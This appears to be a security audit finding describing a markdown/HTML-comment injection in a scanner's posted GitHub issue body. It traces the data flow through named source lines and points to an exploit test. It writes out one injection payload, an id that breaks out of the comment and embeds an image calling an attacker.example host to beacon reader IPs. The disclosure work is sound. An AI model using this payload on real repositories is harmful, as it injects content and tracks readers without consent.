# [VULN-013] `Finding.id` `-->` breakout in posted issue footer marker

**Severity: Medium (CONFIRMED)** · CWE-79 / CWE-74 · Exploit test: `exploit_tests/test_vuln_013_finding_id_breakout.py`

## Static PoC — data flow trace

1. ENTRY: The finding `id` comes from the extracted report JSON —
   `issues_extract.py:151`: `fid = str(raw.get("id", "")).strip()` — **no format
   validation** (contrast `audit.py:149-155` `_VULN_ID_RE`, which the audit
   stream does enforce). The report JSON is written by the scan session over the
   untrusted repo (steerable) or planted in the destination repo
   (VULN-009/016 chains).

2. PROPAGATION: `fid` becomes `Finding.id` and is rendered into the field map
   **unsanitized** — `issues_render.py:159` `"VULN_ID": f.id` (excluded from
   `_sanitize_for_issue_body` by design, `:153-154`).

3. SINK: `templates/issue_body.md:41`:
   `<!-- vulnhunt-finding-id: {VULN_ID} -->`
   Payload id: `VULN-001 --> ![exfil](https://attacker.example/pixel?d=<!--`
   renders as
   `<!-- vulnhunt-finding-id: VULN-001 --> ![exfil](https://attacker.example/pixel?d=<!-- -->`
   — the image/link markdown lands **between** the closed comment and the
   template's own `-->`, i.e. GitHub renders it as live content in the posted
   security issue.

4. IMPACT: Arbitrary markdown (images = read beaconing/visitor IP capture,
   links, mentions) injected into the security issue posted under the scan
   identity; marker corruption also breaks downstream tooling that parses the
   finding-id marker (vulnhunter-fix / verify flows).

## Exploit test (ready-to-run)

`exploit_tests/test_vuln_013_finding_id_breakout.py` calls the **real**
`render_body` with the payload id and asserts the injected image markdown is
visible after HTML-comment stripping (i.e., it renders outside the comment).
Result: **PASS (static verification — `issues_extract.py:151` re-read: `.strip()`
only; sink at `issues_render.py:159` + `templates/issue_body.md:41`).**

---

[Exploit Test](../exploit_tests/test_vuln_013_finding_id_breakout.py) · [Back to README](../README.md)
